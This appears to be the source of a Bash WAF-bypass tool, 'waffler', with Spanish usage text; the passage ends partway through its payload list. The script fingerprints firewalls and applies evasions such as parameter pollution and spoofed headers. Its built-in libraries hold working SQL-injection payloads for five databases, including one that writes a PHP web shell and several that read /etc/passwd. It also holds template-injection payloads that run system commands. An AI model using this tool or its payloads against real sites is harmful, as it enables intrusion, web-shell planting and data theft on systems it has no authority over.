#!/usr/bin/env bash
# waffler - WAF bypass payload tester
# Usage: bash waffler.sh -u "https://target.tld/page?id=1' OR 1=1--"

set -uo pipefail

VERSION="2.0.0"

# -------------------------
# Colors
# -------------------------
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
BOLD='\033[1m'
DIM='\033[2m'
RESET='\033[0m'

# -------------------------
# Defaults
# -------------------------
URL=""
PARAM=""
TIMEOUT=10
FOLLOW_REDIRECTS=0
INSECURE=0
CUSTOM_HEADERS=()
COOKIES=""
USER_AGENT="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
VERBOSE=0
MAX_PAYLOADS=0   # 0 = all
PROXY=""
EVASION="hpp,paramname,headers"  # default: enable common evasions
HTTP_METHOD="GET"
BODY_TEMPLATE=""        # use {{payload}} token to inject each candidate
DELAY_MS=150            # default delay to avoid rate-limit
ALL_PARAMS=0            # fuzz every param in the URL
NO_BENIGN=0             # skip benign baseline request
REQUEST_FILE=""         # raw request file (any extension)
RAW_REQUEST=""
FORCE_BODY_TARGET=0
ONLY_TYPES=""           # comma-separated types to test only (e.g. sqli,xss)
SKIP_TYPES=""           # comma-separated types to skip
AUTO_MODE=0             # enabled when using -r, triggers full testing

banner() {
  echo -e "${CYAN}${BOLD}"
  cat <<'BANNER'
 __      __        __  __ _
 \ \    / /__ _   / _|/ _| |___ _ _
  \ \/\/ / _` | |  _|  _| / -_) '_|
   \_/\_/\__,_| |_| |_| |_\___|_|
BANNER
  echo -e "${RESET}"
  echo -e "  ${DIM}WAF Bypass v${VERSION}${RESET}"
  echo -e "  ${CYAN}✦${RESET} ${BOLD}By El Pingüino de Mario${RESET} ${CYAN}✦${RESET}"
  echo
}

usage() {
  banner
  cat <<EOF
Uso:
  bash waffler.sh -u "URL_COMPLETA"
  bash waffler.sh -r request.txt

Opciones:
  -u URL        URL completa con el payload a probar
  -r FILE       Archivo con request HTTP (txt, req, raw, etc.). Soporta:
                - Burp Suite raw request
                - curl command
                - httpie command
                - Proxy logs (ZAP/Burp)
                - HTTP/1.1 raw request
                Auto-detecta método, host, headers, cookies, body y parámetro.
  -p PARAM      Nombre del parámetro a fuzzear (opcional, auto-detecta)
  -a            Fuzzear TODOS los parámetros de la URL
  -M METHOD     Método HTTP (default: GET). Ej: -M POST
  -d DATA       Body de la petición; usa {{payload}} donde va el candidato.
                Ej: -d '{"user":"{{payload}}","pass":"x"}'
  -e EVASION    Evasiones de transporte (separadas por coma). Default: hpp,paramname,headers
                  hpp        -> duplica el parámetro en la query (HTTP Param Pollution)
                  paramname  -> prueba variantes del nombre del parámetro (case, [], etc.)
                  headers    -> añade headers anti-WAF (X-Forwarded-For, X-Original-URL, ...)
                  chunked    -> Transfer-Encoding: chunked
                  none       -> desactiva evasiones
                Ej: -e none  -e hpp,chunked
  -D MS         Delay en ms entre peticiones (default: 150, usa 0 para desactivar)
  -t SECONDS    Timeout por petición (default: 10)
  -H HEADER     Header personalizado (repetible). Ej: -H "Authorization: Bearer xxx"
  -c COOKIES    Cookies. Ej: -c "session=abc123"
  -A UA         User-Agent personalizado
  -x PROXY      Proxy (ej: http://127.0.0.1:8080)
  -k            Ignorar errores TLS (insecure)
  -L            Seguir redirecciones
  -m NUM        Máximo de payloads a probar por parámetro (0 = todos)
  -T TYPES      Probar solo estos tipos (ej: -T sqli,xss,lfi)
  -X TYPES      Saltar estos tipos (ej: -X xss,ssti)
  -v            Modo verbose
  -h            Mostrar ayuda

Ejemplos:
  bash waffler.sh -u "https://target.com/item.php?id=1' OR 1=1-- -"
  bash waffler.sh -u "https://target.com/search?q=<script>alert(1)</script>"
  bash waffler.sh -u "https://target.com/api/login" -M POST -d '{"user":"admin'"'"' OR 1=1-- -","pass":"x"}' -e hpp,headers
  bash waffler.sh -u "https://target.com/page?file=../../etc/passwd" -p file -e paramname
EOF
}

log()    { echo -e "${BLUE}[*]${RESET} $*"; }
ok()     { echo -e "${GREEN}[+]${RESET} $*"; }
warn()   { echo -e "${YELLOW}[!]${RESET} $*"; }
err()    { echo -e "${RED}[-]${RESET} $*"; }
info()   { echo -e "${CYAN}[i]${RESET} $*"; }

die() { err "$*"; exit 1; }

need_cmd() {
  command -v "$1" >/dev/null 2>&1 || die "Falta el comando requerido: $1"
}

# -------------------------
# Arg parsing
# -------------------------
while getopts ":u:p:t:H:c:A:x:m:kvLhe:M:d:aD:r:T:X:" opt; do
  case "$opt" in
    u) URL="$OPTARG" ;;
    r) REQUEST_FILE="$OPTARG"; AUTO_MODE=1 ;;
    p) PARAM="$OPTARG" ;;
    a) ALL_PARAMS=1 ;;
    M) HTTP_METHOD="$OPTARG" ;;
    d) BODY_TEMPLATE="$OPTARG" ;;
    e) EVASION="$OPTARG" ;;
    D) DELAY_MS="$OPTARG" ;;
    t) TIMEOUT="$OPTARG" ;;
    H) CUSTOM_HEADERS+=("$OPTARG") ;;
    c) COOKIES="$OPTARG" ;;
    A) USER_AGENT="$OPTARG" ;;
    x) PROXY="$OPTARG" ;;
    m) MAX_PAYLOADS="$OPTARG" ;;
    k) INSECURE=1 ;;
    v) VERBOSE=1 ;;
    L) FOLLOW_REDIRECTS=1 ;;
    T) ONLY_TYPES="$OPTARG" ;;
    X) SKIP_TYPES="$OPTARG" ;;
    h) usage; exit 0 ;;
    \?) die "Opción inválida: -$OPTARG (usa -h para ayuda)" ;;
    :)  die "La opción -$OPTARG requiere un argumento" ;;
  esac
done

# Load raw request if provided (auto mode)
if [[ -n "$REQUEST_FILE" ]]; then
  AUTO_MODE=1
  if [[ "$REQUEST_FILE" == "-" ]]; then
    RAW_REQUEST=$(cat)
  else
    [[ -f "$REQUEST_FILE" ]] || die "No existe el archivo de request: $REQUEST_FILE"
    RAW_REQUEST=$(cat -- "$REQUEST_FILE")
  fi
  # Auto mode: enable all params fuzzing if not explicitly set
  if [[ $ALL_PARAMS -eq 0 ]]; then
    ALL_PARAMS=1
  fi
  # Auto mode: ensure evasions are enabled (unless user set none)
  if [[ "$EVASION" == "none" ]]; then
    EVASION="hpp,paramname,headers"
  fi
  # Auto mode: enable UA rotation
  UA_ROTATION=1
fi

if [[ -z "$URL" && -z "$RAW_REQUEST" ]]; then
  usage
  exit 1
fi

need_cmd curl
need_cmd python3

# -------------------------
# URL helpers (python3)
# -------------------------
url_decode() {
  python3 - "$1" <<'PY'
import sys, urllib.parse
print(urllib.parse.unquote_plus(sys.argv[1]))
PY
}

url_encode() {
  python3 - "$1" <<'PY'
import sys, urllib.parse
print(urllib.parse.quote(sys.argv[1], safe=''))
PY
}

url_encode_partial() {
  # encodes but keeps some safe chars for readability in some bypasses
  python3 - "$1" <<'PY'
import sys, urllib.parse
print(urllib.parse.quote(sys.argv[1], safe=''))
PY
}

parse_url_component() {
  # $1=url $2=component (scheme|host|path|query|base)
  python3 - "$1" "$2" <<'PY'
import sys, urllib.parse
url = sys.argv[1]
comp = sys.argv[2]
p = urllib.parse.urlsplit(url)
if comp == 'scheme': print(p.scheme)
elif comp == 'host': print(p.netloc)
elif comp == 'path': print(p.path or '/')
elif comp == 'query': print(p.query)
elif comp == 'base': print(urllib.parse.urlunsplit((p.scheme, p.netloc, p.path or '/', '', '')))
elif comp == 'baseq': print(urllib.parse.urlunsplit((p.scheme, p.netloc, p.path or '/', p.query, '')))
PY
}

extract_params() {
  # prints "name=value" per line (values url-decoded)
  python3 - "$1" <<'PY'
import sys, urllib.parse
url = sys.argv[1]
p = urllib.parse.urlsplit(url)
pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
for k, v in pairs:
    print(k + '\t' + v)
PY
}

rebuild_url() {
  # $1=base_url $2=param_name_to_emit $3=new_value_raw $4=mode(raw|encode) [$5=match_name]
  # $5 optionally names the existing param to replace (for param-name variants);
  # defaults to $2. The emitted key is always $2.
  python3 - "$1" "$2" "$3" "$4" "${5:-$2}" <<'PY'
import sys, urllib.parse, re
url = sys.argv[1]
target_param = sys.argv[2]
new_value = sys.argv[3]
mode = sys.argv[4]  # 'raw' or 'encode'
match_param = sys.argv[5]
p = urllib.parse.urlsplit(url)
pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
out = []
found = False

def is_suspicious(v):
    if not v:
        return False
    vl = v.lower()
    return bool(re.search(r"('|\"|<|>|--|/\*|union|select|\bor\b|\band\b|sleep\(|benchmark\(|\{|\}|\$|%27|%3c|%3e|\.\./)", vl))

def encode_raw(val):
    # preserve existing %xx sequences and common bypass chars, but make transport-safe
    safe_val = val
    # encode unsafe chars for URL transport; keep % as-is to preserve intentional encodings
    replacements = {
        ' ': '%20', '\t': '%09', '\n': '%0a', '\r': '%0d',
        '"': '%22', "'": '%27', '<': '%3C', '>': '%3E', '`': '%60',
        '{': '%7B', '}': '%7D', '|': '%7C', '\\': '%5C',
        '^': '%5E', '[': '%5B', ']': '%5D', '#': '%23'
    }
    for a, b in replacements.items():
        safe_val = safe_val.replace(a, b)
    return safe_val

for k, v in pairs:
    if k.lower() == match_param.lower() and not found:
        if mode == 'encode':
            out.append(urllib.parse.quote(target_param, safe='') + '=' + urllib.parse.quote(new_value, safe=''))
        else:
            out.append(urllib.parse.quote(target_param, safe='') + '=' + encode_raw(new_value))
        found = True
    else:
        vv = v
        # When fuzzing one param, neutralize other suspicious params so they don't trigger the WAF
        if is_suspicious(v):
            vv = 'test'
        out.append(urllib.parse.quote(k, safe='') + '=' + urllib.parse.quote(vv, safe=''))
if not found:
    if mode == 'encode':
        out.append(urllib.parse.quote(target_param, safe='') + '=' + urllib.parse.quote(new_value, safe=''))
    else:
        out.append(urllib.parse.quote(target_param, safe='') + '=' + encode_raw(new_value))
query = '&'.join(out)
print(urllib.parse.urlunsplit((p.scheme, p.netloc, p.path or '/', query, '')))
PY
}

build_body() {
  # $1=payload ; replaces {{payload}} token in BODY_TEMPLATE
  python3 - "$BODY_TEMPLATE" "$1" <<'PY'
import sys
print(sys.argv[1].replace('{{payload}}', sys.argv[2]))
PY
}

build_url_hpp() {
  # $1=url $2=match_name(original param) $3=emit_name $4=payload
  # Replaces first occurrence of match_name with emit_name=payload and
  # appends a duplicate emit_name=payload (HTTP Parameter Pollution).
  python3 - "$1" "$2" "$3" "$4" <<'PY'
import sys, urllib.parse, re
url, match_param, emit_param, new_value = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
p = urllib.parse.urlsplit(url)
pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
out=[]; found=False
def is_suspicious(v):
    if not v: return False
    vl=v.lower()
    return bool(re.search(r"('|\"|<|>|--|/\*|union|select|\bor\b|\band\b|sleep\(|benchmark\(|\{|\}|[$]|%27|%3c|%3e|\.\./)", vl))
for k,v in pairs:
    if k.lower()==match_param.lower() and not found:
        out.append(urllib.parse.quote(emit_param,safe='')+'='+urllib.parse.quote(new_value,safe=''))
        found=True
    else:
        vv = 'test' if is_suspicious(v) else v
        out.append(urllib.parse.quote(k,safe='')+'='+urllib.parse.quote(vv,safe=''))
if not found:
    out.append(urllib.parse.quote(emit_param,safe='')+'='+urllib.parse.quote(new_value,safe=''))
out.append(urllib.parse.quote(emit_param,safe='')+'='+urllib.parse.quote(new_value,safe=''))
query='&'.join(out)
print(urllib.parse.urlunsplit((p.scheme,p.netloc,p.path or '/',query,'')))
PY
}

param_name_variants() {
  # prints candidate param-name spellings for -e paramname
  local name="$1"
  printf '%s\n' "$name"
  printf '%s\n' "$name" | tr '[:lower:]' '[:upper:]'
  printf '%s\n' "$name" | awk '{print toupper(substr($0,1,1)) substr($0,2)}'
  printf '%s[]\n' "$name"
  printf '%s%%00\n' "$name"
}

# Safe string replace helper (literal or simple regex via python) to avoid sed delimiter issues
py_replace() {
  # $1=input $2=mode(regex|literal) $3=pattern $4=replacement $5=flags(optional: i)
  python3 - "$1" "$2" "$3" "$4" "${5:-}" <<'PY'
import sys, re
s, mode, pat, rep, flags = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5]
if mode == 'literal':
    print(s.replace(pat, rep))
else:
    fl = re.IGNORECASE if 'i' in flags.lower() else 0
    print(re.sub(pat, rep, s, flags=fl))
PY
}

# -------------------------
# WAF Detection by signature
# -------------------------
detect_waf() {
  # $1=body_file $2=http_code
  local body_file="$1" code="$2"
  local waf="unknown"
  
  if grep -qiE "(cloudflare|cf-ray|cf-challenge|checking your browser|just a moment|attention required|captcha|challenge platform)" "$body_file" 2>/dev/null; then
    waf="cloudflare"
  elif grep -qiE "(aws|amazon waf|request blocked by aws|aws managed rules)" "$body_file" 2>/dev/null; then
    waf="aws-waf"
  elif grep -qiE "(akamai|akamaighost|akamai technologies|akamaibot)" "$body_file" 2>/dev/null; then
    waf="akamai"
  elif grep -qiE "(modsecurity|mod_security|mod sec|modsecurity.*id|modsecurity.*error)" "$body_file" 2>/dev/null; then
    waf="modsecurity"
  elif grep -qiE "(imperva|incapsula|sucuri|barracuda|fortinet|f5|big-ip|nginx|apache|jetbrains)" "$body_file" 2>/dev/null; then
    waf="generic"
  elif grep -qiE "(access denied|forbidden|blocked|not acceptable|malicious|attack detected)" "$body_file" 2>/dev/null; then
    waf="generic-waf"
  fi
  
  printf '%s' "$waf"
}

get_waf_specific_evasions() {
  # $1=waf_type. Outputs additional evasions
  case "$1" in
    cloudflare)
      echo "headers"  # X-Forwarded-For, etc.
      ;;
    aws-waf)
      echo "headers,paramname"
      ;;
    akamai)
      echo "headers,paramname"
      ;;
    modsecurity)
      echo "hpp,paramname"
      ;;
    *)
      echo "hpp,paramname,headers"
      ;;
  esac
}

# -------------------------
# Detection / heuristics
# -------------------------
detect_attack_type() {
  local payload="$1"
  local p_lc
  p_lc=$(printf '%s' "$payload" | tr '[:upper:]' '[:lower:]')

  local is_sqli=0 is_xss=0 is_lfi=0 is_rce=0 is_ssti=0 is_openredir=0
  local is_nosqli=0 is_ssrf=0 is_xxe=0 is_crlf=0 is_generic=0

  # SQLi indicators
  if printf '%s' "$p_lc" | grep -Eq "(union[[:space:]]+select|select.+from|insert[[:space:]]+into|update.+set|delete[[:space:]]+from|drop[[:space:]]+table|sleep\(|benchmark\(|waitfor[[:space:]]+delay|or[[:space:]]+1=1|and[[:space:]]+1=1|--|#|/\*|xp_cmdshell|information_schema|load_file\(|@@version|char\(|concat\()"; then
    is_sqli=1
  fi
  # quote + boolean-ish
  if printf '%s' "$p_lc" | grep -Eq "('|\"|%27|%22).*(or|and).*(=|like)"; then
    is_sqli=1
  fi

  # XSS indicators
  if printf '%s' "$p_lc" | grep -Eq "(<script|javascript:|onerror=|onload=|onmouseover=|<img|<svg|alert\(|prompt\(|confirm\(|document\.cookie|<iframe|srcdoc=)"; then
    is_xss=1
  fi

  # LFI / path traversal
  if printf '%s' "$p_lc" | grep -Eq "(\.\./|\.\.\\\\|/etc/passwd|/etc/shadow|win\.ini|boot\.ini|php://|file://|expect://|/proc/self)"; then
    is_lfi=1
  fi

  # RCE / command injection
  if printf '%s' "$p_lc" | grep -Eq "(;[[:space:]]*(ls|cat|id|whoami|uname|nc|bash|sh|curl|wget)|\|\|[[:space:]]*(ls|cat|id|whoami)|&&[[:space:]]*(ls|cat|id|whoami)|\`.*\`|\$\(|\|[[:space:]]*(id|whoami|cat))"; then
    is_rce=1
  fi

  # SSTI
  if printf '%s' "$payload" | grep -Eq '(\{\{.*\}\}|\$\{.*\}|<%.*%>|\#\{.*\})'; then
    is_ssti=1
  fi

  # Open redirect
  if printf '%s' "$p_lc" | grep -Eq "(https?://|//[a-z0-9]|%2f%2f|@)"; then
    if printf '%s' "$p_lc" | grep -Eq "(redirect|url|next|return|dest|continue|go|r=|u=|callback|redir)"; then
      is_openredir=1
    fi
  fi

  # NoSQL injection
  if printf '%s' "$p_lc" | grep -Eq '(\$ne|\$gt|\$lt|\$gte|\$lte|\$regex|\$where|\$or|\$and|\$exists|\$nin|\$in|return true|\[?\$ne\]?|true,|false,)'; then
    is_nosqli=1
  fi
  if printf '%s' "$payload" | grep -Eq '\{.*\$.*:.*\}|\[\$'; then
    is_nosqli=1
  fi

  # SSRF
  if printf '%s' "$p_lc" | grep -Eq '(gopher://|dict://|file:///|ftp://|ldap://|tftp://|169\.254\.169\.254|127\.0\.0\.1|localhost|0\.0\.0\.0|2130706433|0x7f|\[::1\]|metadata\.google|100\.100\.100\.200)'; then
    is_ssrf=1
  fi

  # XXE / XML injection
  if printf '%s' "$payload" | grep -Eq '(<!doctype|<!entity|system[[:space:]]+"(file|php|expect)|parameter[[:space:]]+entity|<!\[cdata|<\?xml)'; then
    is_xxe=1
  fi

  # CRLF injection
  if printf '%s' "$payload" | grep -Eq '(%0d|%0a|%250d|%250a|%e5%98%8a|%e5%98%8d|\\r\\n|set-cookie:|location:|%0d%0a)'; then
    is_crlf=1
  fi

  # Generic suspicious
  if printf '%s' "$payload" | grep -Eq '(<%|\$\{?\{|\{\{.*\}\}|\.\./|\|.*;|;.*\||&&|\|\|)'; then
    is_generic=1
  fi

  # Decide priority
  local types=()
  [[ $is_sqli -eq 1 ]] && types+=("sqli")
  [[ $is_nosqli -eq 1 ]] && types+=("nosqli")
  [[ $is_xss -eq 1 ]] && types+=("xss")
  [[ $is_lfi -eq 1 ]] && types+=("lfi")
  [[ $is_ssrf -eq 1 ]] && types+=("ssrf")
  [[ $is_rce -eq 1 ]] && types+=("rce")
  [[ $is_ssti -eq 1 ]] && types+=("ssti")
  [[ $is_xxe -eq 1 ]] && types+=("xxe")
  [[ $is_crlf -eq 1 ]] && types+=("crlf")
  [[ $is_openredir -eq 1 ]] && types+=("openredirect")
  [[ $is_generic -eq 1 ]] && types+=("generic")

  if [[ ${#types[@]} -eq 0 ]]; then
    # fallback heuristics
    if printf '%s' "$payload" | grep -q "'"; then
      types+=("sqli")
    elif printf '%s' "$payload" | grep -q "<"; then
      types+=("xss")
    else
      types+=("generic")
    fi
  fi

  printf '%s\n' "${types[@]}"
}

is_blocked() {
  # $1=http_code $2=body_file $3=baseline_size $4=body_size
  local code="$1" body_file="$2" baseline_size="$3" body_size="$4"

  # Status-based
  case "$code" in
    403|406|429|418|444|000) return 0 ;;
  esac

  # Body keyword-based (common WAF pages)
  if grep -qiE "(access denied|request blocked|forbidden|not acceptable|waf|web application firewall|akamai|cloudflare|imperva|incapsula|mod_security|modsecurity|sucuri|aws waf|barracuda|denied by|blocked by|security policy|attack detected|malicious request|request rejected)" "$body_file" 2>/dev/null; then
    return 0
  fi

  # Cloudflare challenge / interstitial hints
  if grep -qiE "(cf-ray|attention required|just a moment|checking your browser)" "$body_file" 2>/dev/null; then
    # Not always a hard block, but treat as blocked for bypass purposes
    return 0
  fi

  # Some WAFs return 200 with tiny "blocked" page; compare to baseline
  if [[ "$baseline_size" -gt 0 ]]; then
    # if body is very small and baseline was much larger, suspicious
    if [[ "$body_size" -lt 200 && "$baseline_size" -gt 800 ]]; then
      if grep -qiE "(denied|blocked|forbidden|error)" "$body_file" 2>/dev/null; then
        return 0
      fi
    fi
  fi

  return 1
}

looks_like_success() {
  # Heuristic: not blocked and response is "meaningful"
  # $1=http_code $2=body_file $3=baseline_code $4=baseline_size $5=body_size $6=attack_type $7=payload
  local code="$1" body_file="$2" baseline_code="$3" baseline_size="$4" body_size="$5" attack_type="$6" payload="$7"

  # Must not be blocked
  if is_blocked "$code" "$body_file" "$baseline_size" "$body_size"; then
    return 1
  fi

  # 5xx usually not a "clean bypass" (though sometimes useful) - mark as weak
  if [[ "$code" =~ ^5 ]]; then
    return 2
  fi

  # If baseline was blocked (403) and now we get 200/302/404 with different content => strong signal
  if [[ "$baseline_code" =~ ^(403|406|429|000)$ ]] && [[ "$code" =~ ^(200|301|302|304|404)$ ]]; then
    return 0
  fi

  # Reflection / payload evidence for XSS
  if [[ "$attack_type" == "xss" ]]; then
    # check for reflection of key markers
    local marker
    marker=$(printf '%s' "$payload" | sed 's/[^a-zA-Z0-9]//g' | cut -c1-12)
    if [[ -n "$marker" ]] && grep -q "$marker" "$body_file" 2>/dev/null; then
      return 0
    fi
    if grep -qiE "(<script|onerror=|onload=|alert\(|svg|img)" "$body_file" 2>/dev/null; then
      return 0
    fi
  fi

  # SQLi error-based evidence
  if [[ "$attack_type" == "sqli" ]]; then
    if grep -qiE "(sql syntax|mysql|mariadb|postgresql|sqlite|ora-[0-9]+|odbc|sqlstate|unterminated|string literal|syntax error near)" "$body_file" 2>/dev/null; then
      return 0
    fi
  fi

  # LFI evidence
  if [[ "$attack_type" == "lfi" ]]; then
    if grep -qE "(root:.*:0:0:|\\[extensions\\]|daemon:|/bin/bash)" "$body_file" 2>/dev/null; then
      return 0
    fi
  fi

  # Generic: different status/size from baseline blocked response
  if [[ "$code" != "$baseline_code" ]]; then
    return 0
  fi

  # Same code but significantly different size from blocked baseline
  if [[ "$baseline_size" -gt 0 ]]; then
    local diff=$(( body_size - baseline_size ))
    [[ $diff -lt 0 ]] && diff=$(( -diff ))
    local threshold=$(( baseline_size / 5 ))
    [[ $threshold -lt 100 ]] && threshold=100
    if [[ $diff -gt $threshold ]]; then
      return 0
    fi
  fi

  return 1
}

has_sql_error() {
  local body_file="$1"
  grep -qiE "(sql syntax|mysql|mariadb|postgresql|sqlite|ora-[0-9]+|odbc|sqlstate|unterminated|string literal|syntax error near|you have an error in your sql syntax|warning: mysql|mysqli_|pdoexception)" "$body_file" 2>/dev/null
}

# -------------------------
# Database-specific payloads
# -------------------------
seed_mysql() {
  cat <<'EOF'
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT @@version,database(),user()-- -
' UNION SELECT table_name,column_name FROM information_schema.columns-- -
' UNION SELECT table_schema,table_name FROM information_schema.tables-- -
' UNION SELECT 1,load_file('/etc/passwd'),3,4-- -
' UNION SELECT 1,'<?php system($_GET["c"]);?>',3,4 INTO OUTFILE '/var/www/html/x.php'-- -
' AND 1=CAST((SELECT user()) AS CHAR)-- -
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version)))-- -
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version)),1)-- -
' AND (SELECT COUNT(*) FROM information_schema.tables)>0-- -
' AND (SELECT COUNT(*) FROM mysql.user)>0-- -
' /*!00000SELECT*/ * FROM information_schema.tables-- -
' /*!50000SELECT*/ version()-- -
' AND /*!00000*/1=1-- -
' AND/*!00000*/1=1#
'/*!00000UNION*/ SELECT NULL-- -
' AND BENCHMARK(5000000,MD5(1))-- -
' AND SLEEP(5)-- -
' AND (SELECT SLEEP(5))-- -
' AND ROW(1,1)>(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)-- -
' PROCEDURE ANALYSE(EXTRACTVALUE(1,CONCAT(0x7e,version())),1)-- -
' OR 1=1 GROUP BY CONCAT(version(),FLOOR(RAND(0)*2)) HAVING 1=1-- -
' AND 1=1 AND 1=1#comment
' AND 1=1--%00
' AND 1=1%23
' AND 1=1%0A
' AND 1=1%0D
' AND 1=1%5C
EOF
}

seed_postgresql() {
  cat <<'EOF'
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT version(),current_database(),current_user-- -
' UNION SELECT table_name,column_name FROM information_schema.columns-- -
' UNION SELECT table_schema,table_name FROM information_schema.tables-- -
' UNION SELECT 1,pg_read_file('/etc/passwd'),3,4-- -
' UNION SELECT 1,'<?php system($_GET["c"]);?>',3,4-- -
' AND 1=CAST((SELECT version()) AS TEXT)-- -
' AND 1=CONVERT((SELECT version()),USING int)-- -
' AND 1=(SELECT COUNT(*) FROM information_schema.tables)-- -
' AND 1=(SELECT COUNT(*) FROM pg_user)-- -
' AND pg_sleep(5)-- -
' AND (SELECT pg_sleep(5))-- -
' AND 1=(SELECT 1 FROM pg_sleep(5))-- -
' OR 1=1 GROUP BY version() HAVING 1=1-- -
' OR 1=1#comment
' OR 1=1--%00
' OR 1=1%23
' OR 1=1%0A
EOF
}

seed_mssql() {
  cat <<'EOF'
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT @@version,db_name(),user_name()-- -
' UNION SELECT table_name,column_name FROM information_schema.columns-- -
' UNION SELECT table_schema,table_name FROM information_schema.tables-- -
' UNION SELECT 1,((SELECT TOP 1 name FROM sysobjects WHERE xtype='U')),3,4-- -
' AND 1=CAST((SELECT @@version) AS VARCHAR)-- -
' AND 1=CONVERT((SELECT @@version),VARCHAR)-- -
' AND 1=(SELECT COUNT(*) FROM information_schema.tables)-- -
' AND 1=(SELECT COUNT(*) FROM sysobjects)-- -
' AND WAITFOR DELAY '0:0:5'-- -
' AND (SELECT WAITFOR DELAY '0:0:5')-- -
' OR 1=1 GROUP BY @@version HAVING 1=1-- -
' OR 1=1--%00
' OR 1=1%23
EOF
}

seed_oracle() {
  cat <<'EOF'
' UNION SELECT NULL,NULL,NULL FROM dual-- -
' UNION SELECT banner FROM v$version-- -
' UNION SELECT table_name,column_name FROM all_tab_columns-- -
' UNION SELECT owner,table_name FROM all_tables-- -
' AND 1=CAST((SELECT banner FROM v$version) AS VARCHAR)-- -
' AND 1=(SELECT COUNT(*) FROM all_tables)-- -
' AND DBMS_LOCK.SLEEP(5)=1-- -
' OR 1=1 GROUP BY banner HAVING 1=1-- -
' OR 1=1--%00
EOF
}

seed_sqlite() {
  cat <<'EOF'
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT sql FROM sqlite_master-- -
' UNION SELECT name,sql FROM sqlite_master WHERE type='table'-- -
' UNION SELECT 1,load_file('/etc/passwd'),3,4-- -
' AND 1=CAST((SELECT sql FROM sqlite_master) AS TEXT)-- -
' AND 1=(SELECT COUNT(*) FROM sqlite_master)-- -
' AND datetime('now','+5 seconds')>datetime('now')-- -
' OR 1=1 GROUP BY sql HAVING 1=1-- -
EOF
}

# -------------------------
# Template engine specific payloads
# -------------------------
seed_jinja2() {
  cat <<'EOF'
{{7*7}}
{{config}}
{{request}}
{{request.application}}
{{self}}
{{''.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__mro__[2].__subclasses__()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{url_for.__globals__['os'].popen('id').read()}}
{{get_flashed_messages.__globals__['__builtins__']['__import__']('os').popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[127].__init__.__globals__['os'].popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{x.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{''.__class__.__mro__[2].__subclasses__()[407]('id',shell=True,stdout=-1).communicate()}}
{{''.__class__.__mro__[2].__subclasses__()[200].__init__.__globals__['os'].popen('id').read()}}
{{''.__class__.__mro__[2].__subclasses__()[300].__init__.__globals__['os'].popen('id').read()}}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
EOF
}

seed_twig() {
  cat <<'EOF'
{{_self.env.display("id")}}
{{_self.env.cache.clear()|attr("__class__").__init__.__globals__['os'].popen('id').read()}}
{{_self.env.loaders[0].cache.clear()|attr("__class__").__init__.__globals__['os'].popen('id').read()}}
{{app.__class__.__init__.__globals__['os'].popen('id').read()}}
{{_self.env.getFilter("system")}}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
EOF
}

seed_erb() {
  cat <<'EOF'
<%= system('id') %>
<%= exec('id') %>
<%= IO.popen('id').read %>
<%= `id` %>
<%= eval('system("id")') %>
<%= eval('`id`') %>
<%= `ruby -e "system('id')"` %>
<%= `#{'id'}` %>
<%= ENV.fetch('PATH') %>
<%= Dir.entries('/') %>
<%= File.read('/etc/passwd') %>
EOF
}

seed_freemarker() {
  cat <<'EOF'
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
<#assign classloader=object?api.class.protector>
${classloader.loadClass("java.lang.Runtime").getRuntime().exec("id")}
${classloader.loadClass("java.lang.ProcessBuilder").newInstance("id").start()}
<#assign cmd="id"><#assign rt=object?api.class.loadClass("java.lang.Runtime")><#assign exec=rt?api.getRuntime().exec(cmd)>
EOF
}

seed_smarty() {
  cat <<'EOF'
{php}system('id');{/php}
{system('id')}
{exec('id')}
{`id`}
{${system('id')}}
{${exec('id')}}
{phpinfo()}
{include('/etc/passwd')}
EOF
}

# -------------------------
# Canonical payload library (seed payloads per vuln class)
# -------------------------
seed_payloads() {
  # $1 = attack type. Prints one payload per line.
  case "$1" in
    sqli)
      cat <<'EOF'
'
"
')
'))
' OR '1'='1
' OR '1'='1'--
' OR 1=1-- -
' OR 1=1#
admin'--
admin' #
') OR ('1'='1
')) OR (('1'='1
' OR ''='
" OR ""="
'+OR+'1'='1
' OR 1=1 LIMIT 1-- -
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL-- -
' UNION SELECT NULL,NULL,NULL-- -
' UNION ALL SELECT NULL,NULL,NULL-- -
' UNION SELECT 1,2,3-- -
' UNION SELECT @@version,NULL,NULL-- -
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables-- -
' UNION SELECT NULL,version(),NULL-- -
' AND SLEEP(5)-- -
' AND (SELECT SLEEP(5))-- -
'; WAITFOR DELAY '0:0:5'--
' AND BENCHMARK(5000000,MD5(1))-- -
' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))-- -
' AND UPDATEXML(1,CONCAT(0x7e,version()),1)-- -
' AND 1=1-- -
' AND 1=2-- -
' OR 1 LIKE 1-- -
' OR 1 RLIKE 1-- -
' OR 1 REGEXP 1-- -
' OR 'a' LIKE 'a'-- -
'/**/OR/**/1=1--/**/-
'/*!50000OR*/1=1-- -
' oR 1=1-- -
' OR 1=1--%00
